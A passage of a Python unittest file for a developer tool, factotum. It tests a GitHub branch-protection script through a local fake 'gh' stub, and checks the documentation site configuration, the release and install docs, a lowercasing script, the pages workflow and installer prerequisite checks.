            bin_dir.mkdir()
            (tmp / "list.json").write_text(json.dumps(rulesets))
            if fail_list:
                (tmp / "fail_list").write_text("")
            calls = tmp / "calls.txt"
            bodies = tmp / "bodies"
            bodies.mkdir()
            gh = bin_dir / "gh"
            # The fake applies --jq to canned JSON, as the real gh would. It never touches the network.
            gh.write_text(
                '#!/bin/sh\n'
                'echo "$*" >> "%(calls)s"\n'
                'method=GET; q=""; path=""; input=""\n'
                'shift\n'
                'while [ $# -gt 0 ]; do\n'
                '  case "$1" in\n'
                '    --method) method="$2"; shift;;\n'
                '    --jq) q="$2"; shift;;\n'
                '    --input) input="$2"; shift;;\n'
                '    --paginate) ;;\n'
                '    *) path="$1";;\n'
                '  esac\n'
                '  shift\n'
                'done\n'
                'id=$(basename "$path"); [ "$method" = POST ] && id=$((900 + $(wc -l < "%(calls)s")))\n'
                'if [ "$input" = "-" ]; then\n'
                '  cat > "%(tmp)s/in.tmp"\n'
                '  cp "%(tmp)s/in.tmp" "%(bodies)s/$method-$(jq -r .name "%(tmp)s/in.tmp").json"\n'
                '  cp "%(tmp)s/in.tmp" "%(tmp)s/id-$id.json"\n'
                'fi\n'
                'case "$method $path" in\n'
                '  "GET repos/acme/widget/rulesets") [ -f "%(tmp)s/fail_list" ] && { echo "gh: HTTP 502" >&2; exit 1; }; doc=$(cat "%(list)s");;\n'
                '  "POST repos/acme/widget/rulesets") doc="{\\"id\\": $id}";;\n'
                '  "PUT repos/acme/widget/rulesets/"*) doc="{\\"id\\": $id}";;\n'
                '  "GET repos/acme/widget/rulesets/"*) '
                'if [ -f "%(tmp)s/id-$id.json" ]; then doc=$(jq -c "{bypass_actors}" "%(tmp)s/id-$id.json"); '
                'else doc=\'{"bypass_actors": []}\'; fi;;\n'
                '  *) echo "unexpected call: $method $path" >&2; exit 1;;\n'
                'esac\n'
                'if [ -n "$q" ]; then echo "$doc" | jq -r "$q"; else echo "$doc"; fi\n'
                % {"calls": calls, "bodies": bodies, "tmp": tmp, "list": tmp / "list.json"})
            gh.chmod(0o755)
            env = {"PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}", "HOME": str(tmp)}
            result = subprocess.run(["bash", str(script), *args], env=env, capture_output=True, text=True)
            gh_calls = calls.read_text().splitlines() if calls.exists() else []
            sent = {p.name: json.loads(p.read_text()) for p in bodies.iterdir()}
            return result, gh_calls, sent

    def test_branch_protection_creates_missing_rulesets(self):
        result, calls, sent = self._branch_protection([])
        self.assertEqual(result.returncode, 0, result.stderr)
        posts = [c for c in calls if "--method POST" in c]
        self.assertEqual(len(posts), 4)
        self.assertFalse([c for c in calls if "--method PUT" in c])
        self.assertIn("created ruleset main", result.stdout)
        self.assertIn("created ruleset beta", result.stdout)

    def test_branch_protection_updates_rulesets_that_exist(self):
        result, calls, sent = self._branch_protection(
            [{"id": 11, "name": "main"}, {"id": 12, "name": "beta"}, {"id": 13, "name": "other"}])
        self.assertEqual(result.returncode, 0, result.stderr)
        puts = [c for c in calls if "--method PUT" in c]
        self.assertEqual(len(puts), 2)
        self.assertEqual(len([c for c in calls if "--method POST" in c]), 2)
        self.assertIn("repos/acme/widget/rulesets/11", puts[0])
        self.assertIn("repos/acme/widget/rulesets/12", puts[1])
        self.assertIn("updated ruleset main (11)", result.stdout)
        body = sent["PUT-beta.json"]
        self.assertEqual(body["name"], "beta")
        self.assertEqual(body["conditions"]["ref_name"]["include"], ["refs/heads/beta"])
        pr = next(r for r in body["rules"] if r["type"] == "pull_request")
        self.assertEqual(pr["parameters"]["allowed_merge_methods"], ["squash", "merge"])

    def test_branch_protection_manages_the_deletion_rulesets(self):
        result, calls, sent = self._branch_protection(
            [{"id": 31, "name": "protect-beta-from-deletion"}])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("updated ruleset protect-beta-from-deletion (31)", result.stdout)
        self.assertIn("created ruleset protect-main-from-deletion", result.stdout)
        for body, branch in ((sent["PUT-protect-beta-from-deletion.json"], "beta"),
                             (sent["POST-protect-main-from-deletion.json"], "main")):
            self.assertEqual(body["name"], f"protect-{branch}-from-deletion")
            self.assertEqual(body["target"], "branch")
            self.assertEqual(body["conditions"]["ref_name"]["include"], [f"refs/heads/{branch}"])
            self.assertEqual(body["enforcement"], "active")
            self.assertEqual(body["bypass_actors"], [])
            self.assertEqual(body["rules"], [{"type": "deletion"}])

    def test_branch_protection_pages_through_the_ruleset_list(self):
        result, calls, sent = self._branch_protection([])
        listing = [c for c in calls if c.startswith("api repos/acme/widget/rulesets ") and "--method" not in c]
        self.assertTrue(listing)
        for call in listing:
            self.assertIn("--paginate", call)

    def test_branch_protection_stops_on_duplicate_ruleset_names(self):
        result, calls, sent = self._branch_protection(
            [{"id": 21, "name": "main"}, {"id": 22, "name": "main"}])
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("main", result.stderr)
        self.assertIn("21", result.stderr)
        self.assertIn("22", result.stderr)
        self.assertFalse([c for c in calls if "--method" in c])

    def test_branch_protection_checks_every_name_for_duplicates_before_writing(self):
        result, calls, sent = self._branch_protection(
            [{"id": 41, "name": "protect-main-from-deletion"}, {"id": 42, "name": "protect-main-from-deletion"}])
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("protect-main-from-deletion", result.stderr)
        self.assertFalse([c for c in calls if "--method" in c])
        self.assertEqual(sent, {})

    def test_branch_protection_looks_each_ruleset_up_once_and_stops_when_the_lookup_fails(self):
        result, calls, sent = self._branch_protection([{"id": 11, "name": "main"}])
        listing = [c for c in calls if c.startswith("api repos/acme/widget/rulesets ") and "--method" not in c]
        self.assertEqual(len(listing), 5)  # four lookups plus the final listing
        result, calls, sent = self._branch_protection([], fail_list=True)
        self.assertNotEqual(result.returncode, 0)
        self.assertFalse([c for c in calls if "--method" in c])

    def test_branch_protection_prints_the_resulting_bypass_actors(self):
        result, calls, sent = self._branch_protection([{"id": 11, "name": "main"}])
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("bypass_actors main:", result.stdout)
        self.assertIn("bypass_actors beta:", result.stdout)
        self.assertIn("bypass_actors protect-main-from-deletion:", result.stdout)
        # Only main and beta carry the admin bypass; the deletion rulesets print an empty list.
        self.assertEqual(result.stdout.count('"actor_id":5'), 2)
        self.assertIn("bypass_actors protect-main-from-deletion: []", result.stdout)
        self.assertIn("RepositoryRole", result.stdout)

    def test_branch_protection_requires_a_repository_argument(self):
        result, calls, sent = self._branch_protection([], args=())
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("usage", result.stderr)
        self.assertEqual(calls, [])


def nav_pages(items):
    """Collect every page path in a Zensical nav, at any depth."""
    pages = []
    for item in items:
        if isinstance(item, str):
            pages.append(item)
        elif isinstance(item, dict):
            for value in item.values():
                pages.extend(nav_pages(value) if isinstance(value, list) else [value])
    return [p for p in pages if "://" not in p]



class DocsSiteTest(unittest.TestCase):
    def test_every_nav_entry_exists(self):
        config = tomllib.loads((ROOT / "zensical.toml").read_text())
        pages = nav_pages(config["project"]["nav"])
        self.assertTrue(pages)
        for page in pages:
            self.assertTrue((ROOT / "docs" / page).is_file(), page)

    def test_every_page_is_in_the_nav(self):
        config = tomllib.loads((ROOT / "zensical.toml").read_text())
        listed = set(nav_pages(config["project"]["nav"]))
        for path in sorted((ROOT / "docs").rglob("*.md")):
            page = path.relative_to(ROOT / "docs").as_posix()
            self.assertIn(page, listed, f"{page} is not in the nav")

    def test_theme_uses_sidebar_and_the_custom_stylesheet(self):
        project = tomllib.loads((ROOT / "zensical.toml").read_text())["project"]
        features = project["theme"]["features"]
        self.assertNotIn("navigation.tabs", features)
        self.assertNotIn("navigation.sections", features)
        self.assertIn("stylesheets/extra.css", project["extra_css"])
        self.assertTrue((ROOT / "docs" / "stylesheets" / "extra.css").is_file())
        for palette in project["theme"]["palette"]:
            self.assertEqual(palette["primary"], "custom")
            self.assertEqual(palette["accent"], "custom")
        titles = [next(iter(item)) for item in project["nav"]]
        self.assertEqual(
            titles,
            ["home", "getting started", "concepts", "guides", "reference",
             "security and help", "project"],
        )
        palettes = project["theme"]["palette"]
        self.assertEqual(palettes[0]["scheme"], "slate")
        for palette in palettes:
            self.assertNotIn("media", palette)
        css = (ROOT / "docs" / "stylesheets" / "extra.css").read_text()
        colors = re.findall(r"--fct-(?:primary|accent):\s*#([0-9a-fA-F]{6})", css)
        self.assertTrue(colors)
        for color in colors:
            r, g, b = (int(color[i:i + 2], 16) / 255 for i in (0, 2, 4))
            hue = colorsys.rgb_to_hls(r, g, b)[0] * 360
            self.assertTrue(250 <= hue <= 285, f"#{color} hue {hue:.0f}")

    def test_home_is_a_landing_page(self):
        text = (ROOT / "docs" / "index.md").read_text()
        front = re.match(r"---\n(.*?)\n---\n", text, re.S)
        self.assertIsNotNone(front, "docs/index.md has no front matter")
        hidden = re.search(r"hide:\s*\n((?:\s+-\s*\w+\s*\n)+)", front.group(1) + "\n")
        self.assertIsNotNone(hidden, "no hide list")
        for name in ("navigation", "toc"):
            self.assertIn(name, hidden.group(1))
        for needle in (
            "(getting-started.md){ .md-button .md-button--primary }",
            "(install.md){ .md-button }",
            "one command starts your AI lead agent, set up for the client you are working for.",
            "fct work",
            "fct personal",
            "one folder per client",
            "brew install antch57/tap/factotum-beta",
        ):
            self.assertIn(needle, text)
        self.assertEqual(len(re.findall(r'class="fct-cl fct-k[wps]"', text)), 3)
        self.assertEqual(len(re.findall(r'class="fct-st[ "]', text)), 5)
        self.assertEqual(len(re.findall(r'<div class="fct-term">', text)), 2)
        self.assertEqual(len(re.findall(r'<div class="fct-st fct-y"', text)), 1)
        links = re.findall(r'<a href="([^"]+)"', text)
        self.assertEqual(len(links), 3)
        for link in links:
            if link.startswith("https://"):
                self.assertTrue(link.startswith("https://github.com/antch57/factotum"), link)
            else:
                self.assertTrue((ROOT / "docs" / (link.rstrip("/") + ".md")).is_file(), link)
        self.assertNotIn("<script", text)
        self.assertNotIn("fct-win", text)
        css = (ROOT / "docs" / "stylesheets" / "extra.css").read_text()
        land = css[css.index("/* Landing page (docs/index.md)"):]
        self.assertNotIn("gradient(", land)

    def test_overview_opens_getting_started(self):
        config = tomllib.loads((ROOT / "zensical.toml").read_text())
        group = next(i["getting started"] for i in config["project"]["nav"]
                     if "getting started" in i)
        self.assertEqual(group[0], "overview.md")
        text = (ROOT / "docs" / "overview.md").read_text()
        self.assertTrue(text.startswith("# what is factotum"))
        self.assertEqual(re.findall(r"^## .*$", text, re.M)[-1], "## next steps")
        self.assertNotIn("grid cards", text)


class BetaChannelDocsTest(unittest.TestCase):
    def doc(self, *parts):
        return (ROOT.joinpath(*parts)).read_text()

    def test_release_docs_describe_promotion_resync_and_rulesets(self):
        text = self.doc("docs", "release.md")
        for needle in (
            "`beta`",
            "X.Y.Z-beta.N",
            "merge commit",
            "squash",
            "sync-beta.yml",
            "RELEASE_TOKEN",
            "factotum-beta",
            "branch-protection.sh",
        ):
            self.assertIn(needle, text)
        self.assertNotIn("factotum@beta", text)

    def test_release_docs_describe_the_tap_auto_merge(self):
        text = self.doc("docs", "release.md")
        for needle in (
            "--match-head-commit",
            "digest",
            "superseded",
            "left open",
            "concurrency",
            "older version",
            "HOMEBREW_TAP_TOKEN is not set",
        ):
            self.assertIn(needle, text)
        self.assertNotIn("once the tap pull request is merged", text)

    def test_release_docs_describe_the_auto_merging_sync(self):
        text = self.doc("docs", "release.md")
        for needle in ("--auto --merge", "allow auto-merge", "conflicting"):
            self.assertIn(needle, text)

    def test_release_docs_describe_the_environments(self):
        text = self.doc("docs", "release.md")
        for needle in (
            "## environments",
            "`beta` environment",
            "`stable` environment",
            "deployment branch polic",
            "required reviewers",
            "gh api -X PUT repos/<owner>/<repo>/environments/",
            "deployment-branch-policies",
            "releases/tag/",
        ):
            self.assertIn(needle, text)

    def test_release_docs_describe_the_beta_docs_site(self):
        text = self.doc("docs", "release.md")
        for needle in ("## docs site", "/beta/", "version switcher", "run workflow"):
            self.assertIn(needle, text)

    def test_release_docs_make_branch_protection_optional(self):
        text = self.doc("docs", "release.md")
        self.assertIn("scripts/branch-protection.sh <owner>/<repo>", text)
        self.assertNotIn("openspec/changes", text)
        self.assertIn("optional", text)
        self.assertIn("never run automatically", text)
        self.assertIn("bypass actors", text)
        self.assertIn("workflow_dispatch", text)
        self.assertIn("does not trigger CI", text)
        self.assertIn("newer than", text)
        self.assertNotIn("the rest of this step", text)
        self.assertNotRegex(text, r"RELEASE_TOKEN[^\n]*(is required|must)")

    def test_the_tag_check_example_follows_version(self):
        text = self.doc("docs", "release.md")
        self.assertNotIn("--check --tag v0.0.0", text)
        self.assertIn('--check --tag "v$(cat VERSION)"', text)

    def test_install_docs_give_the_beta_install_and_the_switch(self):
        text = self.doc("docs", "install.md")
        self.assertIn("brew install antch57/tap/factotum-beta", text)
        self.assertIn("brew unlink factotum && brew link factotum-beta", text)
        self.assertIn("brew unlink factotum-beta && brew link factotum", text)
        self.assertNotIn("factotum@beta", text)
        self.assertIn("fct", text)

    def test_readme_names_the_beta_formula_and_links_the_install_docs(self):
        text = self.doc("README.md")
        self.assertIn("factotum-beta", text)
        self.assertNotIn("factotum@beta", text)
        self.assertIn("docs/install.md", text)

    def test_contributing_targets_beta(self):
        text = self.doc("CONTRIBUTING.md")
        self.assertIn("`beta`", text)
        self.assertIn("hotfix", text)


class VersionedFormulaDocsTest(unittest.TestCase):
    def doc(self, *parts):
        return (ROOT.joinpath(*parts)).read_text()

    def test_docs_describe_versioned_formulae(self):
        needles = {
            ("docs", "install.md"): ("factotum@", "keg-only", "brew --prefix", "brew link --force", "fct-beta",
                                    "factotum use", "factotum use beta", "factotum upgrade", "factotum upgrade --beta"),
            ("docs", "release.md"): (
                "Formula/",
                "factotum@<version>.rb",
                "keg_only :versioned_formula",
                "backfill",
                "never rewritten",
                "Aliases/fct-beta",
            ),
            ("README.md",): ("factotum@", "factotum use", "factotum upgrade", "factotum upgrade --beta"),
            ("docs", "reference", "commands.md"): ("factotum use", "factotum upgrade", "factotum upgrade --beta"),
            ("docs", "concepts", "outward-guard.md"): ("fct upgrade",),
        }
        for parts, wanted in needles.items():
            text = self.doc(*parts)
            self.assertNotIn("factotum@beta", text)
            for needle in wanted:
                self.assertIn(needle, text, f"{'/'.join(parts)}: {needle}")


class DocsStyleTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        spec = importlib.util.spec_from_file_location("lowercase_docs", ROOT / "scripts" / "lowercase_docs.py")
        cls.tool = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(cls.tool)

    def test_lowercases_prose_and_keeps_acronyms(self):
        rows = [
            ("## Quick start", "## quick start"),
            ("Factotum runs on macOS.", "factotum runs on macos."),
            ("I use GitHub and OpenSpec.", "i use github and openspec."),
            ("[Install and update](install.md)", "[install and update](install.md)"),
            ("![Factotum logo](assets/logo.svg)", "![factotum logo](assets/logo.svg)"),
            ('!!! note "Claude Code"', '!!! note "claude code"'),
            ('=== "From a checkout"', '=== "from a checkout"'),
            ("Use the CLI for PRs, SHA-256 and RELEASE_TOKEN.", "use the CLI for PRs, SHA-256 and RELEASE_TOKEN."),
            ("Bump MAJOR.MINOR.PATCH by **Hand**.", "bump MAJOR.MINOR.PATCH by **hand**."),
        ]
        for source, expected in rows:
            with self.subTest(source=source):
                self.assertEqual(self.tool.lowercase_markdown(source + "\n"), expected + "\n")

    def test_keeps_code_links_and_markup(self):
        rows = [
            ("```sh\nFactotum 0.3.0\n```\n", "```sh\nFactotum 0.3.0\n```\n"),
            ("Run `factotum --version` Now\n", "run `factotum --version` now\n"),
            ("[Docs](https://github.com/OWNER/REPO/Docs)\n", "[docs](https://github.com/OWNER/REPO/Docs)\n"),
            ('<div class="grid cards" markdown>\n', '<div class="grid cards" markdown>\n'),
            (":material-folder:{ .lg .middle } **A Client**\n", ":material-folder:{ .lg .middle } **a client**\n"),
            ("---\nhide:\n  - navigation\n---\n\n# Home\n", "---\nhide:\n  - navigation\n---\n\n# home\n"),
            ("See Aliases/fct and AGENTS.md\n", "see Aliases/fct and AGENTS.md\n"),
            ("Stops With `Claude Code <x> is\nToo Old` Today\n", "stops with `Claude Code <x> is\nToo Old` today\n"),
            ("-   Four Spaces\n\n    Indented Prose\n", "-   four spaces\n\n    indented prose\n"),
            (
                '<div\n  class="Foo"\n  title="A > B"\n  id="Bar">Some Text\n',
                '<div\n  class="Foo"\n  title="A > B"\n  id="Bar">some text\n',
            ),
        ]
        for source, expected in rows:
            with self.subTest(source=source):
                self.assertEqual(self.tool.lowercase_markdown(source), expected)

    def test_rewrite_is_idempotent_and_check_reports_files(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            page = root / "docs" / "page.md"
            page.parent.mkdir()
            page.write_text("## Quick Start\n")
            (root / "AGENTS.md").write_text("## Quick Start\n")
            out = subprocess.run(
                [sys.executable, str(ROOT / "scripts" / "lowercase_docs.py"), "--check", "--root", tmp],
                capture_output=True, text=True,
            )
            self.assertEqual(out.returncode, 1)
            self.assertIn("docs/page.md", out.stdout)
            self.assertNotIn("AGENTS.md", out.stdout)
            self.assertEqual(page.read_text(), "## Quick Start\n")
            self.assertEqual(self.tool.rewrite(root), ["docs/page.md"])
            self.assertEqual(page.read_text(), "## quick start\n")
            self.assertEqual(self.tool.rewrite(root), [])
            self.assertEqual(self.tool.main(["--check", "--root", tmp]), 0)

    def test_zensical_text_values_are_lowercased(self):
        source = (
            'site_name = "Factotum"\n'
            'repo_url = "https://github.com/OWNER/REPO"\n'
            'repo_name = "OWNER/REPO"\n'
            'nav = [\n'
            '  { "Home" = "index.md" },\n'
            '  { "Getting started" = [\n    "overview.md",\n  ] },\n'
            ']\n'
            '[[project.theme.palette]]\n'
            'toggle.name = "Switch to light mode"\n'
            '[[project.extra.social]]\n'
            'name = "Factotum on GitHub"\n'
        )
        result = self.tool.lowercase_zensical(source)
        self.assertEqual(
            result,
            source.replace('"Factotum"', '"factotum"').replace('"Home"', '"home"')
            .replace('"Getting started"', '"getting started"')
            .replace("Switch to light mode", "switch to light mode")
            .replace("Factotum on GitHub", "factotum on github"),
        )
        self.assertEqual(tomllib.loads(result)["repo_url"], "https://github.com/OWNER/REPO")

    def test_docs_are_lowercase(self):
        self.assertEqual(self.tool.check(ROOT), [], "run python3 scripts/lowercase_docs.py")


class DocsWorkflowTest(unittest.TestCase):
    def test_pages_workflow_pins_zensical_exactly(self):
        workflow = (ROOT / ".github" / "workflows" / "pages.yml").read_text()
        self.assertRegex(workflow, r'pip install "zensical==\d+\.\d+\.\d+"')
        self.assertIn("zensical build --clean --strict", workflow)
        self.assertFalse((ROOT / "scripts" / "docs.sh").exists())

    def test_pages_workflow_deploys_both_channels_in_one_artifact(self):
        workflow = (ROOT / ".github" / "workflows" / "pages.yml").read_text()
        for line in (
            "      - main\n      - beta\n",
            "workflow_dispatch:",
            "ref: main",
            "ref: beta",
            "path: tools",
            "tools/scripts/docs_site.py --channel stable",
            "tools/scripts/docs_site.py --channel beta",
            "site/beta",
            "name: docs",
            "cancel-in-progress: false",
            "pages: write",
            "id-token: write",
        ):
            self.assertIn(line, workflow)
        self.assertEqual(workflow.count("actions/upload-pages-artifact"), 1)
        self.assertEqual(workflow.count("zensical build --clean --strict"), 2)
        self.assertEqual(workflow.count("persist-credentials: false"), 3)
        order = [
            "path: tools",
            "ref: main",
            "ref: beta",
            "tools/scripts/docs_site.py --channel stable",
            "tools/scripts/docs_site.py --channel beta",
            "zensical build --clean --strict",
            "actions/upload-pages-artifact",
        ]
        positions = [workflow.index(item) for item in order]
        self.assertEqual(positions, sorted(positions))
        self.assertLess(workflow.rindex("zensical build --clean --strict"), positions[-1])
        for gone in ("github.sha", "github-pages", "sed -i"):
            self.assertNotIn(gone, workflow)

    def load_docs_site(self):
        path = ROOT / "scripts" / "docs_site.py"
        self.assertTrue(path.is_file(), "scripts/docs_site.py is missing")
        spec = importlib.util.spec_from_file_location("docs_site", path)
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        return module

    def prepare(self, channel, tree, owner="o", repo="r"):
        docs_site = self.load_docs_site()
        argv = ["--channel", channel, "--tree", str(tree), "--owner", owner, "--repo", repo]
        stderr = io.StringIO()
        with contextlib.redirect_stderr(stderr), contextlib.redirect_stdout(io.StringIO()):
            code = docs_site.main(argv)
        return code, stderr.getvalue()

    def make_tree(self):
        tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, tmp, True)
        (tmp / "docs").mkdir()
        shutil.copy(ROOT / "zensical.toml", tmp / "zensical.toml")
        return tmp

    def test_docs_site_prepares_each_channel(self):
        page = "the formula seeds use `OWNER/REPO`.\n"
        expected = {
            "stable": ("factotum", "https://o.github.io/r/", "edit/main/docs/"),
            "beta": ("factotum beta", "https://o.github.io/r/beta/", "edit/beta/docs/"),
        }
        for channel, (name, url, edit) in expected.items():
            with self.subTest(channel=channel):
                tree = self.make_tree()
                (tree / "docs" / "release.md").write_text(page)
                code, err = self.prepare(channel, tree)
                self.assertEqual(code, 0, err)
                project = tomllib.loads((tree / "zensical.toml").read_text())["project"]
                self.assertEqual(project["site_name"], name)
                self.assertEqual(project["site_url"], url)
                self.assertEqual(project["edit_uri"], edit)
                self.assertEqual(project["repo_url"], "https://github.com/o/r")
                config = (tree / "zensical.toml").read_text()
                self.assertNotRegex(config, r"OWNER|REPO")
                self.assertEqual((tree / "docs" / "release.md").read_text(), page)
                html = (tree / ".docs-channel" / "main.html").read_text()
                self.assertIn('<nav class="fct-version"', html)
                self.assertIn("https://o.github.io/r/beta/", html)
                self.assertEqual(html.count('aria-current="page"'), 1)
                links = re.findall(r"<a [^>]*>[^<]*</a>", html.split('<nav class="fct-version"')[1])
                current = [link for link in links if 'aria-current="page"' in link]
                self.assertEqual(len(current), 1)
                self.assertIn(f">{channel}</a>", current[0])
                self.assertIn(">stable</a>", html)
                self.assertIn(">beta</a>", html)
                self.assertEqual('<meta name="robots" content="noindex">' in html, channel == "beta")
                self.assertEqual("{% block announce %}" in html, channel == "beta")
                self.assertIn('href="https://o.github.io/r/"', html)

    def test_docs_site_refuses_conflicting_trees(self):
        own_dir = self.make_tree()
        config = own_dir / "zensical.toml"
        config.write_text(config.read_text().replace("[project.theme]\n", '[project.theme]\ncustom_dir = "mine"\n'))
        code, err = self.prepare("stable", own_dir)
        self.assertNotEqual(code, 0)
        self.assertIn("custom_dir", err)
        has_beta = self.make_tree()
        (has_beta / "docs" / "beta").mkdir()
        code, err = self.prepare("stable", has_beta)
        self.assertNotEqual(code, 0)
        self.assertIn("docs/beta", err)

    def test_docs_site_switcher_style_follows_the_theme_palette(self):
        style = self.load_docs_site().STYLE
        # the header text color comes from the active palette; a fixed or primary-bg color is
        # unreadable on the light header
        self.assertNotRegex(style, r"#[0-9a-fA-F]{3,8}\b|rgba?\(|hsla?\(")
        self.assertNotIn("--md-primary-bg-color", style)
        self.assertIn("color:inherit", style)

    def test_docs_site_switcher_script_keeps_clicks_safe(self):
        docs_site = self.load_docs_site()
        script = docs_site.SCRIPT
        for needle in (
            'method:"HEAD"',
            "r.ok?target:fallback",
            "function(){location.href=fallback;}",
            "e.preventDefault()",
            "e.stopPropagation()",
            "e.ctrlKey||e.metaKey||e.shiftKey||e.altKey||e.button",
        ):
            self.assertIn(needle, script)
        self.assertLess(script.index("e.ctrlKey"), script.index("e.preventDefault()"))
        self.assertLess(script.index("e.preventDefault()"), script.index("fetch("))

    def test_docs_site_switcher_script_carries_the_palette_across_channels(self):
        script = self.load_docs_site().SCRIPT
        # the theme keys the palette by the site path, so each channel has its own copy
        for needle in (
            '".__palette"',
            "localStorage.getItem(",
            "localStorage.setItem(",
            "[data-md-component=palette]",
            "try{",
        ):
            self.assertIn(needle, script)
        # a click copies the choice over before it navigates; the keys come from the home paths
        click = script.index("function onSwitch(")
        call = script.index("mirror(cur,other)")
        self.assertLess(call, script.index("fetch("))
        # a palette toggle copies the new choice over straight away, so a later click has it
        toggle = script.index("[data-md-component=palette]")
        self.assertIn("setTimeout(carry,0)", script[toggle:click])
        self.assertIn("function carry(){mirror(", script)
        self.assertIn("home[from]+", script)
        self.assertIn("home[to]+", script)

    def test_docs_site_switcher_script_mirrors_the_palette_on_modified_clicks(self):
        script = self.load_docs_site().SCRIPT
        click = script.index("function onSwitch(")
        handler = script[click:]
        # a ctrl/cmd/middle click opens a new tab: the palette is copied before the modifier
        # check returns, and the default is left alone so the browser opens the tab
        self.assertLess(handler.index("mirror(cur,other)"), handler.index("e.ctrlKey"))
        self.assertLess(handler.index("e.ctrlKey"), handler.index("e.preventDefault()"))
        self.assertRegex(handler, r"e\.button\)return;")
        # a middle click fires auxclick, not click, so the same handler listens for both
        self.assertRegex(script, r'nav\.addEventListener\("auxclick",\s*onSwitch\)')
        self.assertRegex(script, r'nav\.addEventListener\("click",\s*onSwitch\)')

    def test_docs_site_refuses_unusable_configs(self):
        config_for = lambda tree: tree / "zensical.toml"
        cases = {
            "no site_name line": (lambda c: re.sub(r"(?m)^site_name.*\n", "", c), "site_name"),
            "no theme section": (lambda c: c.replace("[project.theme]\n", "[project.other]\n"), "project.theme"),
            "invalid toml": (lambda c: c + "\n[[broken\n", ""),
        }
        for label, (change, message) in cases.items():
            with self.subTest(case=label):
                tree = self.make_tree()
                config = config_for(tree)
                config.write_text(change(config.read_text()))
                code, err = self.prepare("stable", tree)
                self.assertNotEqual(code, 0)
                self.assertIn(message, err)

    def test_docs_site_substitutes_owner_and_repo_in_one_pass(self):
        tree = self.make_tree()
        code, err = self.prepare("stable", tree, owner="myREPOs", repo="OWNER-docs")
        self.assertEqual(code, 0, err)
        project = tomllib.loads((tree / "zensical.toml").read_text())["project"]
        self.assertEqual(project["repo_url"], "https://github.com/myREPOs/OWNER-docs")
        self.assertEqual(project["repo_name"], "myREPOs/OWNER-docs")

    def test_docs_site_refuses_unsafe_owner_or_repo(self):
        for owner, repo in (('a"b', "r"), ("o", "r/x"), ("o", "r\\1"), ("", "r"), ("o", "a b")):
            with self.subTest(owner=owner, repo=repo):
                tree = self.make_tree()
                before = (tree / "zensical.toml").read_text()
                code, err = self.prepare("stable", tree, owner=owner, repo=repo)
                self.assertNotEqual(code, 0)
                self.assertIn("owner", err)
                self.assertEqual((tree / "zensical.toml").read_text(), before)



class InstallScriptTest(unittest.TestCase):
    """install.sh and uninstall.sh."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.home = self.tmp / "home"
        self.prefix = self.tmp / "bin"
        self.stubs = self.tmp / "stubs"
        for path in (self.home, self.prefix, self.stubs):
            path.mkdir(parents=True)

    def test_check_reports_a_missing_claude(self):
        for name, body in (("uname", "echo Darwin"), ("brew", "exit 0"), ("python3", "exit 0"),
                           ("git", "exit 0"), ("gh", "exit 0")):
            stub = self.stubs / name
            stub.write_text("#!/bin/sh\n%s\n" % body)
            stub.chmod(0o755)
        env = {"HOME": str(self.home), "PATH": f"{self.stubs}{os.pathsep}/usr/bin{os.pathsep}/bin"}
        result = subprocess.run(["bash", str(ROOT / "install.sh"), "--check", "--prefix", str(self.prefix)],
                                env=env, capture_output=True, text=True)
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn("Missing prerequisites", result.stdout)
        self.assertRegex(result.stdout, r"(?m)^  - claude")

    def test_installer_installs_no_copilot_hook(self):
        text = (ROOT / "install.sh").read_text()
        self.assertNotIn("install-hooks", text)
        self.assertNotRegex(text, r"(?m)^\s*(have )?copilot\b")

